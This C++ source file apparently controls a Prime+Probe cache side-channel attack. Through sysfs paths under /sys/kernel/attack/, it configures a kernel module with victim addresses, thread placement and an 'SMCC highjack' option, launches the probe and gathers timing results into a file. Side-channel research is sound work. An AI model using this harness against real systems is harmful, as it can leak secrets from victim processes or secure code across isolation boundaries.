extern "C"{
    #include "ppc/pp.h"
    #include "ppc/arm/mutex.h"
}
extern "C"{
    #include "fast_attack/main.h"
    void *get_uncached_mem( size_t size);
    void last_opti(void);;
    void start_attack_signal(void);
    void end_attack_signal(void);
}
#include <vector>
#include <cstdlib>
#include <signal.h>
#include <cstring>
#include <array>
#include "stdio.h"
#include <thread>
#include <pthread.h>
#include <unistd.h>
#include <time.h>
#include <algorithm>
#include <pthread.h>
#include <mutex>
#include <string>
#include "attack/main.hh"
#include "file_out.hh"
#include <random>
#include <map>
#include <stdio.h>
#include <string>
#include <sstream>
#include <vector>
#include <iomanip>

//from caches.cpp
PpCacheDescr_t* get_caches_struct();

void exit_run(int);
extern "C"{
    void czoom_launch(void);
    void czoom_stop(void);
}

void kernel_module_write(const char* devfspath,std::string message){
    FILE* fp=fopen(devfspath,"r+");
    fwrite(message.c_str(),1,message.size(),fp);
    fclose(fp);
};

std::string kernel_module_read(const char* devfspath,size_t n){
    char* buf=new char[n];
    FILE* fp=fopen(devfspath,"r+");
    fread(buf,1,n,fp);
    fclose(fp);
    std::string out{buf};
    delete buf;
    return out;
}




template< typename T >
std::string int_to_hex( T i )
{
  std::stringstream stream;
  stream << "0x" 
         << std::setfill ('0') << std::setw(sizeof(T)*2) 
         << std::hex << i;
  return stream.str();
}
void start_kernel(void){
        kernel_module_write("/sys/kernel/attack/pp_launch","1");
        czoom_launch();
       
}
void kernel_mode_signal(int no){
    if(no==SIGUSR1){//ready
        //printf("kernel_mode USR1\n");
        start_kernel();
    }
    if(no==SIGUSR2){//finish
        printf("kernel_mode USR2\n");
        //effective stop (always stop the attack)
        kernel_module_write("/sys/kernel/attack/pp_get_result_vec","1");
    }
}

std::string kernel_module_read_all(char* devfspath_write_buf_size,char* devfspath_read_buff,size_t buff){
    kernel_module_write(devfspath_write_buf_size,std::to_string(buff));
    return kernel_module_read(devfspath_read_buff,buff);
}


int kernel_module_attack(std::vector<std::string> victim_list,size_t res_size){
        int curr_cpu=sched_getcpu();
        printf("KERNEL MODULE ATTACK\n");
        printf("attack on cpu=%i\n",curr_cpu);
        fflush(stderr);fflush(stdout);
        size_t attack_thread=(ATTACK_THREAD!=-1)?ATTACK_THREAD:curr_cpu;
        std::string config_str="";
        

        uint32_t probe_mode=0;
        if(REVERSE){
            probe_mode|=1;
        }
        if(ALWAYS_PRIME){
            probe_mode|=2;//overprime
        }
        if(PRE_PRIME){
            probe_mode|=4;//pre-prime 
        }

        //pp_configure string
        //ASSOC,L1_ALIAS,VIC_UNCACHED,SHUFFLE_MODE,smcc_highjack,probe_mode
        config_str+=std::to_string(ASSOC);config_str+=",";
        config_str+=std::to_string(L1_ALIAS);config_str+=",";
        config_str+=std::to_string((int)VIC_UNCACHED);config_str+=",";
        std::string shuffle_mode=PP_SHUFFLE_STR;
        config_str+=shuffle_mode;config_str+=",";
        config_str+=std::to_string((int)KERNEL_SMCC_HIGHJACK);config_str+=",";//SMCC_highjack
        config_str+=std::to_string(probe_mode);config_str+=",";//probe_mode
        config_str+=std::to_string(attack_thread);config_str+=",";//
        config_str+=std::to_string(VICTIM_THREAD);config_str+=",";//
        config_str+=std::to_string(ATTACK_CACHE_UNSTUCKING);config_str+=",";//attack cache unstucking
        config_str+=std::to_string(VICTIM_CACHE_UNSTUCKING);config_str+=",";//Victim cache unstucking
        config_str+=std::to_string(ATTACK_SLOW_DOWN);
        kernel_module_write("/sys/kernel/attack/pp_configure",config_str);

        //res array init
        kernel_module_write("/sys/kernel/attack/pp_init_result_vec",std::to_string(res_size));

        //victim addr list
        std::string victim_list_str="";
        for(size_t i=0;i<victim_list.size();i++){
            if(i!=0)victim_list_str+=",";
            victim_list_str+=victim_list[i];
        }
        kernel_module_write("/sys/kernel/attack/pp_init_victim",victim_list_str);

        if(USR_READY){//skipping signal
            start_kernel();
        }else{
            //waiting USR ready        
            while(!USR_READY){
                usleep(1);
            }
        }
        BaseFileOutput& out_file=BaseFileOutput::get_file("output.res");
        //sleep(1);
        std::string pending_attack="";
        std::string pending_result="";
        int status;
        do{
            usleep(1);
            pending_attack=kernel_module_read("/sys/kernel/attack/pp_launch",10);
           //printf("kern_atk(%li):%s",pending_attack.size(),pending_attack.c_str());
           status=std::stoi(pending_attack);
           if(status==6 || status==7){//table FULL
                if(KERNEL_NO_RES_RESET){//no result vector reset
                    break; //exiting the while loop
                }
                
                 //recovering results
                do{
                    pending_result=kernel_module_read_all(
                        "/sys/kernel/attack/pp_get_result_vec_all"
                        ,"/sys/kernel/attack/pp_get_result_vec_all",4096);
                    //printf("%s",pending_result.c_str());
                    out_file.push((char*)pending_result.c_str(),pending_result.size());
                }while(pending_result!="");
           }
        }while(status>0);
        czoom_stop();
        printf("Kernel module has finished status:%s\n",pending_attack.c_str());
       
        //recovering remaining result
        do{
            pending_result=kernel_module_read_all(
                        "/sys/kernel/attack/pp_get_result_vec_all"
                        ,"/sys/kernel/attack/pp_get_result_vec_all",4096);
            //printf("%s",pending_result.c_str());
            out_file.push((char*)pending_result.c_str(),pending_result.size());
        }while(pending_result!="");

        exit_run(1);
        return 0;
}
